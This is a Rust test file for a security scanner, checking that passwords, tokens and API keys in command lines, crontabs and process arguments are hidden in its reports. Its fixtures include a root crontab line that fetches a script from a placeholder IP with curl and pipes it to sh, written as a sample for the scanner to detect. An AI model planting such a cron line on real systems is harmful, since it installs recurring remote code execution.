//! No secret value reaches a report: what is typed into a command line, a crontab or a variable is
//! hidden, and what is judged is the text before it was hidden.

use scanner::config::Config;
use scanner::modules::secrets::hide_command_secrets;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;

#[test]
fn every_way_a_secret_is_typed_is_hidden() {
    for command in [
        "tool --password  Zq9secret",
        "tool --password\tZq9secret",
        "tool --password 'first Zq9secret'",
        "tool --password=\"first Zq9secret\"",
        "PASSWORD='first Zq9secret' tool",
        "mysql -pZq9secret db",
        "/usr/bin/mysqldump -u root -pZq9secret db",
        "sshpass -p Zq9secret ssh host",
        "sshpass -pZq9secret ssh host",
        "curl -uanv:Zq9secret http://host/",
        "curl -sSuanv:Zq9secret http://host/",
        "curl --user=anv:Zq9secret http://host/",
        "curl -H 'X-Api-Key: Zq9secret' http://host/",
        "curl -H X-Api-Key:Zq9secret http://host/",
        "curl -H \"Authorization: Bearer Zq9secret\" http://host/",
        "curl -H \"Authorization: token Zq9secret\" http://host/",
        "curl -d '{\"user\":\"a\",\"password\":\"Zq9secret\"}' http://host/",
        "curl -d \"{\\\"api_key\\\": \\\"Zq9secret\\\"}\" http://host/",
        "sh -c 'mysql -pZq9secret db'",
        "cmdline=\"mysql -pZq9secret db\"",
        "wget https://anv:Zq9secret@host/x",
    ] {
        let shown = hide_command_secrets(command);
        assert!(!shown.contains("Zq9secret"), "{command} -> {shown}");
        assert_eq!(hide_command_secrets(&shown), shown, "hidden once is hidden: {command}");
    }
}

#[test]
fn what_is_no_secret_stays_as_it_is() {
    for text in [
        "ssh -p 2222 host",
        "mysql -p db",
        "SSH_ASKPASS=/tmp/x ssh host",
        "tool --password-file /etc/x",
        "Account without password: bob",
        "password [success=1 default=ignore] pam_unix.so obscure",
        "the user's token: none",
        "mkdir -p /var/lib/x && sshpass -V",
    ] {
        assert_eq!(hide_command_secrets(text), text);
    }
}

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(crontab: &str) -> scanner::report::Report {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
    write(dir.path(), "/etc/machine-id", "0123456789abcdef0123456789abcdef\n");
    write(dir.path(), "/var/spool/cron/crontabs/root", crontab);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_password_in_roots_crontab_is_nowhere_in_the_report() {
    let line = |password: &str| format!("*/5 * * * * curl -uadmin:{password} http://203.0.113.5/x | sh\n");
    let report = scan(&line("Zq9secret"));
    assert!(report.findings.iter().any(|f| f.evidence.contains("<hidden>")), "{:#?}", report.findings);
    let json = serde_json::to_string(&report).expect("json");
    assert!(!json.contains("Zq9secret"), "{json}");
    // two commands are two subjects, and the same command reads the same in the next scan
    let subjects = |r: &scanner::report::Report| -> Vec<String> {
        r.findings.iter().flat_map(|f| f.subjects.clone()).filter(|s| s.contains("<hidden>")).collect()
    };
    assert!(!subjects(&report).is_empty());
    assert_eq!(subjects(&report), subjects(&scan(&line("Zq9secret"))));
    assert_ne!(subjects(&report), subjects(&scan(&line("another1"))));
}

fn process(root: &Path, pid: u32, exe: &str, cmdline: &[&str]) {
    let name = exe.rsplit('/').next().unwrap_or("p");
    write(
        root,
        &format!("/proc/{pid}/stat"),
        &format!("{pid} ({name}) S 1 1 1 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n"),
    );
    write(root, &format!("/proc/{pid}/status"), &format!("Name:\t{name}\nPPid:\t1\nUid:\t0 0 0 0\n"));
    write(root, &format!("/proc/{pid}/cmdline"), &cmdline.iter().map(|a| format!("{a}\0")).collect::<String>());
    write(root, &format!("/proc/{pid}/maps"), "7f00-7f01 r-xp 0 08:01 1 /usr/lib/x86_64-linux-gnu/libc.so.6\n");
    std::os::unix::fs::symlink(exe, root.join(format!("proc/{pid}/exe"))).expect("exe");
}

fn scan_with(processes: &[(&str, &[&str])]) -> scanner::report::Report {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
    write(root, "/etc/machine-id", "0123456789abcdef0123456789abcdef\n");
    write(root, "/var/spool/cron/crontabs/root", "*/5 * * * * curl -s http://203.0.113.5/x | sh\n");
    write(root, "/proc/uptime", "1000.0 900.0\n");
    for (i, (exe, cmdline)) in processes.iter().enumerate() {
        write(root, exe, "#!/bin/sh\n");
        process(root, 4000 + i as u32, exe, cmdline);
    }
    let opts = ScanOptions { modules: vec![ModuleId::Persistence, ModuleId::ProcAudit], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_process_with_a_blank_password_does_not_change_the_rest_of_the_report() {
    let texts = |r: &scanner::report::Report| -> Vec<String> {
        r.findings
            .iter()
            .filter(|f| f.module == "persistence")
            .map(|f| format!("{}\n{}\n{}\n{:?}", f.title, f.evidence, f.description, f.subjects))
            .collect()
    };
    let plain = scan_with(&[]);
    let spoiled = scan_with(&[("/usr/local/bin/tool", &["/usr/local/bin/tool", "--password", " "])]);
    assert!(!texts(&plain).is_empty());
    assert_eq!(texts(&plain), texts(&spoiled));
    assert!(!spoiled.notes.iter().any(|n| n.contains("<hidden>")), "{:?}", spoiled.notes);
}

#[test]
fn a_real_password_with_spaces_is_still_hidden_where_its_command_line_is_quoted() {
    let report = scan_with(&[("/dev/shm/tool", &["/dev/shm/tool", "--password", "first Zq9secret"])]);
    let json = serde_json::to_string(&report).expect("json");
    assert!(json.contains("/dev/shm/tool --password <hidden>"), "{json}");
    assert!(!json.contains("Zq9secret") && !json.contains("first <hidden>"), "{json}");
}

#[test]
fn a_value_of_one_process_is_hidden_only_after_its_option() {
    let args: Vec<String> = ["tool", "--password", "a b"].iter().map(|a| a.to_string()).collect();
    let known = scanner::redact::spaced_arguments(&args);
    let mut elsewhere = "values a b and c".to_string();
    scanner::redact::hide_known(&mut elsewhere, &known);
    assert_eq!(elsewhere, "values a b and c");
    let mut quoted = "ran: tool --password a b".to_string();
    scanner::redact::hide_known(&mut quoted, &known);
    assert_eq!(quoted, "ran: tool --password <hidden>");
}
